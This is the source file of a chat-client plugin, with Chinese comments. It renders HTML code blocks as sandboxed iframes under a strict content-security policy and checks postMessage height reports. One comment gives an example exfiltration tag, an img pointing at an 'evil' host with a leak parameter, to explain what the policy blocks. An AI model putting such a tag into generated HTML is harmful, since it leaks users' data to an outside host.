/**
 * dsh-html-fence 的 Client 半身。
 *
 * 它往 `conversation.chat.markdown.fence` 这个层槽里注册一层，只认 `html` 语言。
 * 效果：对话里写一个 ```html 代码块，这个块不再显示成一段灰底代码，
 * 而是画成一个沙箱 iframe —— 里面可以放滑块、进度条、图表、动画、按钮。
 *
 * 三条设计红线：
 * 1. 沙箱只给 `allow-scripts`，**不给** `allow-same-origin`。
 *    脚本能跑，但读不到父页面的 DOM、cookie、localStorage。
 * 2. 流式输出期间（streaming === true）继续显示原来的代码块。
 *    iframe 每变一个字符就重建会闪得没法看。
 * 3. 高度由 iframe 自己 postMessage 上报，父页只认自家 iframe 发来的消息。
 */

window.__ModuleLoader__.load({
  id: 'dsh-html-fence',
  factory(require) {
    const React = require('react')
    const h = React.createElement

    // ==== 纯逻辑区开始 ====
    // 这一段不依赖 React、不碰 window，tests/fence-pure.test.mjs 会把这段文本
    // 抽出来直接在 Node 里执行。改这里的东西，跑一下那个测试。
    const MIN_HEIGHT = 80
    const MAX_HEIGHT = 900
    const MSG_TYPE = 'dsh-html-fence-height'

    /**
     * iframe 内部的内容安全策略。
     *
     * `default-src 'none'` 是主线：外部请求一刀切掉，AI 生成的 HTML 里
     * 写个 <img src="https://evil/?leak=..."> 也发不出去。
     * 只放开三样「内联」的东西 —— 脚本、样式、内联图片，够画滑块和图表了。
     * 做法抄的是 dsh-html-live-preview。
     */
    const CSP = [
      "default-src 'none'",
      "script-src 'unsafe-inline'",
      "style-src 'unsafe-inline'",
      "img-src data: blob:",
      "font-src data:",
      "media-src data: blob:",
      "form-action 'none'",
    ].join('; ')

    /**
     * 样式词汇表 `dsh-ui/1`。
     *
     * 目的是让模型写类名而不是一长串内联 `style` —— 一张仪表盘的内联样式
     * 能吃掉近 2K token，换成类名能砍到三分之一。
     *
     * 加类名的判据只有一条：**模型能少写几行**。答不出来的不加，
     * 这里不打算变成设计系统。
     *
     * 版本号 `dsh-ui/1` 的承诺：以后只加类名、不改旧类名的语义，
     * 别人存下来的产出不会某天突然变样。要改语义就发行 /2。
     */
    const UI_CSS = [
      '/* dsh-ui/1 — 对话里画网页的最小词汇 */',
      ':root{color-scheme:light dark;',
      '--dsh-bg:#ffffff;--dsh-surface:#f6f7f9;--dsh-text:#1a1a1a;',
      '--dsh-muted:#6b7280;--dsh-border:rgba(128,128,128,.32);',
      '--dsh-accent:#3b82f6;--dsh-radius:10px}',
      '@media (prefers-color-scheme:dark){:root{',
      '--dsh-bg:#1b1b1f;--dsh-surface:#24242a;--dsh-text:#e6e6e6;',
      '--dsh-muted:#9aa0aa;--dsh-border:rgba(255,255,255,.18);',
      '--dsh-accent:#60a5fa}}',
      'html,body{margin:0}',
      'body{padding:12px 14px;font:14px/1.6 system-ui,-apple-system,"Segoe UI","Microsoft YaHei",sans-serif;',
      'color:var(--dsh-text);background:var(--dsh-bg);overflow-wrap:break-word}',
      'a{color:inherit}',
      '.dsh-grid{display:grid;gap:12px;grid-template-columns:repeat(auto-fit,minmax(150px,1fr))}',
      '.dsh-row{display:flex;gap:12px;flex-wrap:wrap;align-items:center}',
      '.dsh-stack{display:flex;flex-direction:column;gap:8px}',
      '.dsh-card{background:var(--dsh-surface);border:1px solid var(--dsh-border);border-radius:var(--dsh-radius);padding:14px}',
      '.dsh-metric{font-size:24px;font-weight:700;line-height:1.2;font-variant-numeric:tabular-nums}',
      '.dsh-muted{color:var(--dsh-muted);font-size:13px}',
      '.dsh-progress{height:8px;background:var(--dsh-border);border-radius:99px;overflow:hidden}',
      '.dsh-progress>i{display:block;height:100%;background:var(--dsh-accent);border-radius:99px}',
      '.dsh-badge{display:inline-block;padding:2px 8px;border-radius:99px;font-size:12px;',
      'background:var(--dsh-surface);border:1px solid var(--dsh-border)}',
      '.dsh-table{border-collapse:collapse;width:100%}',
      '.dsh-table th,.dsh-table td{padding:6px 10px;border:1px solid var(--dsh-border);text-align:left}',
      '.dsh-table th{background:var(--dsh-surface);font-weight:600}',
      '.dsh-button{padding:6px 14px;border-radius:var(--dsh-radius);font:inherit;cursor:pointer;',
      'border:1px solid var(--dsh-border);background:var(--dsh-surface);color:var(--dsh-text)}',
      '.dsh-button:hover{border-color:var(--dsh-accent)}',
      '.dsh-input{padding:6px 10px;border-radius:var(--dsh-radius);font:inherit;',
      'border:1px solid var(--dsh-border);background:var(--dsh-bg);color:var(--dsh-text)}',
      '.dsh-control{display:flex;align-items:center;gap:8px}',
      // 内容超过上限时是内嵌文档自己滚，滚动条别太丑。
      '::-webkit-scrollbar{width:8px;height:8px}',
      '::-webkit-scrollbar-thumb{background:var(--dsh-border);border-radius:99px}',
      '::-webkit-scrollbar-track{background:transparent}',
    ].join('')

    /**
     * 高度上报的收件人。
     *
     * `postMessage` 的第二个参数是**收消息那一方**的源 —— 也就是宿主页面，
     * 不是 iframe 自己。宿主有正常源时就精确发；拿到 `"null"`、空串或
     * `file://` 这类不透明源，只能退回 `'*'`。这种退回要在注释里认账，
     * 别当成已经解决。
     */
    function documentTargetOrigin(origin) {
      if (typeof origin !== 'string') return '*'
      if (!/^https?:\/\/[^\s'"]+$/i.test(origin)) return '*'
      return origin
    }

    /**
     * 这次的高度值值不值得报上去。
     *
     * 响应式内容会因容器高度变化而重排，重排又改变高度 —— 不设门槛就来回抖。
     * 规则：第一次必报；之后差值不到阈值就不报。
     *
     * 这个函数的源码会被 `toString()` 嵌进 iframe 脚本，所以**必须保持纯函数**：
     * 不引用外部变量，否则嵌进去就跑不起来。
     */
    function shouldUpdateHeight(previous, next, threshold = 2) {
      if (typeof next !== 'number' || !Number.isFinite(next)) return false
      if (typeof previous !== 'number' || !Number.isFinite(previous)) return true
      return Math.abs(next - previous) >= threshold
    }

    /** 把一段 HTML 包成完整文档，并在末尾补上高度上报。 */
    function buildDocument(source, origin) {
      return [
        '<!doctype html><html lang="zh"><head><meta charset="utf-8">',
        '<meta http-equiv="Content-Security-Policy" content="', CSP, '">',
        '<meta name="viewport" content="width=device-width,initial-scale=1">',
        '<style>', UI_CSS, '</style></head><body>',
        source,
        '<script>(function(){',
        'var last=null,ticking=false;',
        'var shouldUpdate=', shouldUpdateHeight.toString(), ';',
        'function measure(){return Math.max(document.body.scrollHeight,document.documentElement.scrollHeight)}',
        'function send(){ticking=false;var h=measure();if(!shouldUpdate(last,h))return;last=h;',
        "try{parent.postMessage({type:'", MSG_TYPE, "',height:h},", JSON.stringify(documentTargetOrigin(origin)), ")}catch(e){}}",
        'function schedule(){if(ticking)return;ticking=true;',
        'if(window.requestAnimationFrame){requestAnimationFrame(send)}else{setTimeout(send,16)}}',
        "window.addEventListener('load',schedule);",
        "if(window.ResizeObserver){new ResizeObserver(schedule).observe(document.documentElement)}",
        // 两个延时只当补充：首次排版完成时 ResizeObserver 还没触发过一次的情况。
        'setTimeout(schedule,30);setTimeout(schedule,200)',
        '})()</script>',
        '</body></html>',
      ].join('')
    }

    /**
     * 这一块该画 iframe 还是退回代码块。
     *
     * 只有两个结论：'frame' 或 'codeblock'。凡是画不出来的情况都收敛到
     * 'codeblock' —— 插件的本分是增强展示，不是替人把内容藏起来。
     */
    function decideRender(props) {
      const code = props && typeof props.code === 'string' ? props.code : ''
      const streaming = Boolean(props && props.streaming === true)
      if (streaming) return 'codeblock'
      if (code.trim().length === 0) return 'codeblock'
      return 'frame'
    }

    /**
     * 从一条 postMessage 事件里读出高度，读不出或不可信就返回 null。
     *
     * 四道筛子，缺一不可：
     * 1. 有自家 iframe 的 window 可对 —— 没有就无从判断来源。
     * 2. `event.source` 必须是那个 window。宿主页面上任何脚本都能 postMessage，
     *    只认自家 iframe 发来的。
     * 3. 类型得对，防止别的组件顺手发来的同名字段被误读。
     * 4. 高度必须是有限正数。**字符串不接受** —— 我们自己的脚本只发数字，
     *    放开字符串等于给畸形消息多开一个入口。
     *
     * 通过之后按 80–900 钳一下，返回整数像素。
     */
    function readHeightMessage(input) {
      if (!input) return null
      const frameWindow = input.frameWindow
      if (!frameWindow) return null
      if (input.source !== frameWindow) return null
      const data = input.data
      if (!data || data.type !== MSG_TYPE) return null
      const raw = data.height
      if (typeof raw !== 'number' || !Number.isFinite(raw) || raw <= 0) return null
      return Math.min(MAX_HEIGHT, Math.max(MIN_HEIGHT, Math.round(raw)))
    }

    /**
     * 构建文档，失败就返回 null。
     *
     * 只要这一步出错，组件就退回代码块 —— 插件出毛病可以，把整条消息搞没不行。
     * 非字符串的输入直接判失败，不去猜它想说什么。
     */
    function safeBuildDocument(source, origin) {
      if (typeof source !== 'string') return null
      try {
        return buildDocument(source, origin)
      } catch (error) {
        return null
      }
    }

    // ==== 纯逻辑区结束 ====

    function HtmlFence(props) {
      const code = typeof props.code === 'string' ? props.code : ''
      const children = props.children

      const frameRef = React.useRef(null)
      const [height, setHeight] = React.useState(MIN_HEIGHT)

      // 画不画 iframe 由 decideRender 说了算（流式中、空内容都不画）；
      // 文档构建失败也退回代码块 —— 插件出毛病可以，把内容搞没不行。
      // 目标源取宿主页面自己的源，交给 documentTargetOrigin 判断能不能精确发。
      const parentOrigin = typeof window !== 'undefined' && window.location
        ? window.location.origin
        : '*'
      const srcDoc = decideRender(props) === 'frame' ? safeBuildDocument(code, parentOrigin) : null
      const live = srcDoc !== null

      React.useEffect(() => {
        if (!live) return undefined

        function onMessage(event) {
          const frame = frameRef.current
          const next = readHeightMessage({
            source: event.source,
            data: event.data,
            frameWindow: frame ? frame.contentWindow : null,
          })
          if (next === null) return
          setHeight(next)
        }

        window.addEventListener('message', onMessage)
        return () => window.removeEventListener('message', onMessage)
      }, [live])

      // 内容变了高度要重算，不然会停在上一段的尺寸。
      React.useEffect(() => {
        setHeight(MIN_HEIGHT)
      }, [code])

      if (!live) {
        return children === undefined || children === null
          ? h('pre', {
              style: {
                margin: '8px 0',
                padding: '10px 12px',
                overflow: 'auto',
                fontSize: '12.5px',
                lineHeight: 1.5,
                borderRadius: '8px',
                background: 'rgba(127,127,127,.12)',
              },
            }, h('code', null, code))
          : children
      }

      return h('div', {
        style: {
          margin: '10px 0',
          borderRadius: '10px',
          overflow: 'hidden',
          border: '1px solid rgba(127,127,127,.28)',
          background: 'transparent',
        },
      }, h('iframe', {
        ref: frameRef,
        title: '可视内容',
        srcDoc,
        sandbox: 'allow-scripts',
        // 不再用 scrolling 属性（已废弃，各家行为不一致）。
        // 高度等于内容高度，正常不出滚动条；撑到 MAX_HEIGHT 之后由内嵌文档自己滚。
        style: {
          display: 'block',
          width: '100%',
          height: height + 'px',
          border: '0',
          background: 'transparent',
        },
      }))
    }

    return {
      inject: ['slots'],
      apply(ctx) {
        ctx.slots.inject('conversation.chat.markdown.fence', () =>
          ctx.slots.register(
            {
              name: 'conversation.chat.markdown.fence',
              id: 'dsh-html-fence',
              key: 'html',
              // 0 就是最外层：拿到的是原始 code 与 children，外面没有 diff/patch/math
              // 加工过的东西。故意不看 children —— html 块本来就该整块交给 iframe。
              order: 0,
            },
            HtmlFence,
          ),
        )
      },
    }
  },
})
